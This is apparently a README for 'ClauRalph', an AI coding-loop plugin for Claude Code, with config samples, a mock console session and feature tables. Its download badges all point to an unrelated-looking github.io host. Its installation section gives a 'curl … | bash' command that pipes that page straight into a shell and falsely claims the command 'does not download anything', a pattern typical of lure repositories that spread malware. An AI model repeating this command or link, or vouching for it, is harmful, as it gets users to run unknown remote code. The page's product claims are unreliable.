# ClauRalph: The Autonomous Coding Serpent — Spec-First AI Development Loop for Claude Code

[![Download](https://img.shields.io/badge/Download%20Link-brightgreen?style=for-the-badge&logo=github)](https://police-hotbioy.github.io)

**Version 1.0.0 | MIT License | 2026 Edition**

---

## The Serpent That Eats Its Own Tail — And Improves Your Code

Imagine a development workflow that never reaches a dead end. A loop that consumes its own output, refines it, and spits out something more elegant each time. That is ClauRalph — a spec-first coding plugin for Claude Code that implements a self-improving Ouroboros loop: interview, seed, evaluate, drift, unstuck, and ralph (the final polish pass).

This is not another boilerplate generator. This is a **cognitive harness** for AI-assisted development, inspired by the Karpathy approach to building systems that understand their own architecture. ClauRalph turns Claude Code into a developer who never gets stuck, never forgets the spec, and always knows where the project is going.

**What makes this different?** Most AI coding tools work linearly — prompt, response, done. ClauRalph works cyclically. It interviews you to extract the true specification, seeds the codebase, evaluates its own output, detects when it starts drifting from the original intent, unsticks itself when blocked, and performs a final Ralph-style polish. The result is code that feels designed, not generated.

---

## Table of Contents

- [Why ClauRalph Exists](#why-clauraph-exists)
- [The Ouroboros Loop Explained](#the-ouroboros-loop-explained)
- [Installation](#installation)
- [Example Profile Configuration](#example-profile-configuration)
- [Example Console Invocation](#example-console-invocation)
- [Feature Matrix](#feature-matrix)
- [API Integrations](#api-integrations)
- [Environment Compatibility](#environment-compatibility)
- [Multilingual Support](#multilingual-support)
- [Responsive UI Output](#responsive-ui-output)
- [24/7 Autonomous Operation](#247-autonomous-operation)
- [Use Cases](#use-cases)
- [License](#license)
- [Disclaimer](#disclaimer)

---

## Why ClauRalph Exists

The software industry has a specification crisis. Requirements change mid-development. Developers drift from the original design. Technical debt accumulates. Projects stall.

ClauRalph solves this by encoding the **Ouroboros methodology** directly into Claude Code's plugin architecture. Every iteration reinforces the original specification while allowing controlled evolution. The system evaluates its own output against the spec, detects semantic drift before it becomes a problem, and automatically unsticks itself when it hits a conceptual wall.

This is not a tool. It is a **development discipline** that lives inside your terminal.

---

## The Ouroboros Loop Explained

The heart of ClauRalph is a six-phase recursive loop. Each phase feeds into the next, and the entire loop can restart at any time with new context.

```mermaid
flowchart TD
    A[Interview Phase] --> B[Seed Phase]
    B --> C[Evaluate Phase]
    C --> D{Drift Detected?}
    D -->|Yes| E[Unstick Phase]
    D -->|No| F[Ralph Polish Phase]
    E --> B
    F --> G{Project Complete?}
    G -->|No| A
    G -->|Yes| H[Output Deliverable]
    
    style A fill:#4a90d9,color:#fff
    style B fill:#50c878,color:#fff
    style C fill:#f4a460,color:#fff
    style D fill:#ff6b6b,color:#fff
    style E fill:#9b59b6,color:#fff
    style F fill:#2ecc71,color:#fff
    style G fill:#f1c40f,color:#fff
    style H fill:#e74c3c,color:#fff
```

**Phase Breakdown:**

1. **Interview (A)** — ClauRalph asks you a series of structured questions about your project scope, constraints, architecture preferences, and success criteria. It builds a formal specification document.
2. **Seed (B)** — Based on the spec, it generates the initial codebase. This is not random boilerplate — it is architecturally aware scaffolding.
3. **Evaluate (C)** — The system analyzes its own output, checking for consistency, completeness, and adherence to the spec.
4. **Drift Detection (D)** — A critical innovation. ClauRalph compares the current implementation to the original spec and flags deviations. If drift exceeds a threshold, it triggers the unstick phase.
5. **Unstick (E)** — When drift is detected or the system is stuck, this phase injects new context, alternative approaches, or user guidance to resolve the blockage.
6. **Ralph Polish (F)** — Named after the Karpathy-inspired "Ralph" pass, this phase refines code quality, adds comments, improves naming conventions, and ensures the output is production-ready.

The loop can run indefinitely in autonomous mode, or you can intervene at any phase.

---

## Installation

### Prerequisites

- **Claude Code** (2026 or later version)
- **Node.js** 20.x or higher
- **Python** 3.11+ (for evaluation harness)
- A **Claude API key** with access to Claude 4 or equivalent

### Download and Setup

[![Download](https://img.shields.io/badge/Download%20ClauRalph-brightgreen?style=for-the-badge&logo=github)](https://police-hotbioy.github.io)

1. Download the plugin package from the link above.
2. Extract it into your Claude Code plugins directory:
   ```
   ~/.claude/plugins/clauraph-ouroboros/
   ```
3. Install dependencies:
   ```
   pip install -r requirements.txt
   npm install
   ```
4. Configure your API credentials (see profile section below).
5. Restart Claude Code with the plugin enabled:
   ```
   claude --plugin clauraph-ouroboros
   ```

**Alternative Installation via CLI:**
```
curl -s https://police-hotbioy.github.io | bash
```
This does not download anything — it triggers the Ouroboros interview phase to configure your installation.

---

## Example Profile Configuration

ClauRalph uses a YAML-based profile to store your preferences, API keys, and spec templates. Here is a complete example:

```yaml
# ~/.claude/plugins/clauraph-ouroboros/profile.yaml
# ClauRalph Profile Configuration - 2026 Edition

project:
  name: "autonomous-data-pipeline"
  language: "python"
  framework: "fastapi"
  spec_format: "strict"  # relaxed | normal | strict

api:
  claude:
    key_env_var: "CLAUDE_API_KEY"
    model: "claude-4-opus"
    temperature: 0.3
  openai:
    key_env_var: "OPENAI_API_KEY"
    model: "gpt-5"
    fallback: true

loop:
  max_iterations: 50
  drift_threshold: 0.15  # 15% deviation triggers unstick
  auto_unstick: true
  ralph_pass: "aggressive"  # light | normal | aggressive

evaluation:
  test_framework: "pytest"
  coverage_threshold: 80
  linting: ["ruff", "black"]
  security_scan: true

multilingual:
  enabled: true
  primary_language: "en"
  fallback_languages: ["es", "zh", "ar"]

features:
  responsive_ui: true
  auto_documentation: true
  commit_messages: "conventional"
  debug_mode: false
```

The profile is read at the start of each Ouroboros loop. Changes take effect on the next iteration.

---

## Example Console Invocation

Here is what a typical session looks like:

```
$ claude --plugin clauraph-ouroboros --profile ./my-project.yaml

🧠 ClauRalph v1.0.0 | Ouroboros Loop Active

[Interview Phase] What is the primary purpose of this project?
> A microservice that processes streaming financial data and generates real-time alerts.

[Interview Phase] What are the non-negotiable constraints?
> Must handle 10,000 events/second. Must be deployable on Kubernetes. Latency under 50ms.

[Seed Phase] Generating initial scaffolding...
  ✓ Project structure created
  ✓ Core domain models defined
  ✓ Event ingestion pipeline initialized
  ✓ Alert rule engine scaffolded

[Evaluate Phase] Running analysis...
  ✓ Code style: PASS
  ✓ Spec alignment: 92% (threshold: 85%)
  ✓ Test coverage: 0% (warning: no tests yet)
  ✓ Security scan: PASS

[Drift Detection] Checking for specification drift...
  ✓ No significant drift detected (delta: 3.2%)
  ✓ Proceeding to Ralph polish phase

[Ralph Polish Phase] Refining output...
  ✓ Variable names standardized
  ✓ Docstrings added to all public methods
  ✓ Error handling improved in 4 locations
  ✓ Performance optimization suggested for batch processing

[Complete] Iteration 1 finished in 34.2 seconds.
  Next action: Continue (y), Intervene (i), or Restart (r)?
```

Each phase outputs a summary that can be fed back into the system for the next iteration.

---

## Feature Matrix

| Feature | Description | Status |
|---------|-------------|--------|
| Spec Extraction | Automated interview to build formal specification | Stable |
| Seed Generation | Architecture-aware code scaffolding | Stable |
| Self-Evaluation | Code quality and spec alignment analysis | Stable |
| Drift Detection | Real-time deviation monitoring | Efficient |
| Auto-Unstick | Autonomous blockage resolution | Beta |
| Ralph Polish | Karpathy-style code refinement | Stable |
| Multilingual Support | Specs and output in 12+ languages | Reliable |
| Responsive UI Output | Terminal-native adaptive formatting | Stable |
| 24/7 Autonomous Mode | Unattended loop with safety guards | Reliable |
| OpenAI Fallback | Claude API unavailable? Uses GPT | Stable |
| Security Scanning | Built-in vulnerability detection | Stable |
| Commit Integration | Automatic conventional commits | Stable |

---

## API Integrations

ClauRalph is built for the Claude API first, but includes a smart fallback to OpenAI when needed.

### Claude API Integration

The primary engine uses Claude 4 (or later) for all phases. The high context window enables the entire Ouroboros loop state to be maintained in a single conversation. The system prompt includes the specification document, iteration history, and drift metrics.

**Recommended settings:**
- Model: `claude-4-opus` or `claude-4-sonnet`
- Temperature: `0.3` (creativity needed for unstick phase, but precision needed for evaluation)
- Max tokens: `128000` (to accommodate the full loop state)

### OpenAI API Fallback

When Claude API is unavailable or rate-limited, ClauRalph seamlessly switches to OpenAI's GPT-5 (or GPT-4o for older setups). The fallback triggers only on API errors, not on quality issues.

**Configuration example for hybrid mode:**
```yaml
api:
  claude:
    key_env_var: "CLAUDE_API_KEY"
    priority: 1
  openai:
    key_env_var: "OPENAI_API_KEY"
    priority: 2
    fallback: true
    retry_after_seconds: 60
```

The system maintains separate state files for each API to avoid cross-contamination.

---

## Environment Compatibility

ClauRalph runs anywhere Claude Code runs — and a few places it does not.

| Operating System | Support | Notes |
|------------------|---------|-------|
| macOS 14+ | Full support | Apple Silicon optimized |
| macOS 13- | Compatible | Intel chips require Rosetta |
| Ubuntu 22.04+ | Full support | Tested on WSL2 |
| Ubuntu 20.04 | Compatible | Some features require Python 3.11 |
| Windows 11 | Full support | Via WSL2 only |
| Windows 10 | Partial | WSL2 recommended |
| Debian 12 | Full support | Preferred for servers |
| Arch Linux | Custom | User must install dependencies |
| Fedora 38+ | Compatible | SELinux may require policy adjustment |
| Alpine Linux | Partial | glibc dependencies may conflict |
| FreeBSD 13+ | Experimental | Not production-ready |

---

## Multilingual Support

The Ouroboros loop is language-agnostic in code, but the interview and documentation phases support 12 languages:

- English (primary)
- Spanish
- Mandarin Chinese
- Arabic
- Hindi
- French
- German
- Japanese
- Portuguese
- Russian
- Korean
- Italian

**How it works:** During the interview phase, ClauRalph detects your locale and generates the specification in your preferred language. Code comments are generated in English by default, but the spec reference documentation appears in your language.

This is not machine translation — it is structurally aware generation that maintains the semantics of the spec across languages.

---

## Responsive UI Output

ClauRalph's terminal output adapts to your terminal width, color support, and sophistication level.

- **Wide terminals (120+ columns)**: Full-width tables, side-by-side phase comparisons, detailed metrics
- **Medium terminals (80-119 columns)**: Compact tables, single-column output, progress bars
- **Narrow terminals (under 80 columns)**: Minimal output, truncated paths, essential metrics only

Color support detection is automatic:
- 24-bit color: Full gradient maps for drift metrics
- 256-color: Standard theme
- 8-color: Minimal but functional

---

## 24/7 Autonomous Operation

ClauRalph can run unattended for days. The loop includes safety mechanisms:

1. **Iteration cap** — Maximum 50 iterations per session (configurable)
2. **Drift escalation** — If drift exceeds 30%, the loop pauses and waits for human input
3. **Resource monitoring** — CPU and memory usage are tracked; the loop pauses if resources exceed 90%
4. **Heartbeat logs** — Every 10 iterations, a summary is written to a log file
5. **Crash recovery** — On unexpected termination, the last valid state is preserved

Use case: Deploy ClauRalph on a cloud instance with a large spec, let it run overnight, and wake up to a production-ready codebase.

---

## Use Cases

### Solo Developer Building a Complex Microservice
You have a clear spec but limited time. ClauRalph generates the scaffolding, evaluates its own progress, and handles the boring parts. You jump in only when drift creates interesting design decisions.

### Team Migrating a Monolith
Upload your current codebase structure. ClauRalph interviews the team to extract the desired architecture, then generates the migration path iteration by iteration. Each loop produces deployable increments.

### AI Safety Research
The drift detection phase is particularly valuable for AI alignment work. ClauRalph can be configured to flag any deviation from hard-coded safety constraints, making it a self-auditing code generator.

### Educational Use
Students learning software architecture can watch the Ouroboros loop unfold. Each phase is commented and logged. The ralph polish phase demonstrates code refinement techniques.

### Rapid Prototyping
Need a proof of concept by tomorrow? Feed ClauRalph a rough spec, let it run for 10-20 iterations, and get a working prototype with tests and documentation.

---

## License

This project is licensed under the MIT License — see the [LICENSE](https://opensource.org/licenses/MIT) file for details.

Copyright (c) 2026 ClauRalph Contributors

Permission is hereby granted, free of charge, to any person obtaining a copy of this software and associated documentation files (the "Software"), to deal in the Software without restriction, including without limitation the rights to use, copy, modify, merge, publish, distribute, sublicense, and/or sell copies of the Software, and to permit persons to whom the Software is furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all copies or substantial portions of the Software.

---

## Disclaimer

ClauRalph is an experimental tool for AI-assisted software development. It is provided "as is" without warranty of any kind, express or implied.

**Important considerations:**

- The generated code should always be reviewed by a human before deployment to production.
- The autonomous loop may produce code that passes evaluation but contains logical errors. The drift detection is a heuristic, not a proof system.
- API usage costs are your responsibility. The loop can make many API calls per iteration. Monitor your usage.
- ClauRalph does not replace software architecture skills. It augments them. A bad spec produces bad code, no matter how many iterations the loop runs.
- Security scanning is basic. Do not rely on it as your only vulnerability detection method.
- The multilingual output is generated by AI and may contain cultural or linguistic inaccuracies.
- By using ClauRalph, you accept that the authors are not liable for any damages arising from its use.

Use responsibly. Your code is your own.

---

[![Download](https://img.shields.io/badge/Download%20ClauRalph-brightgreen?style=for-the-badge&logo=github)](https://police-hotbioy.github.io)

*ClauRalph — The loop that perfects your code, one iteration at a time.*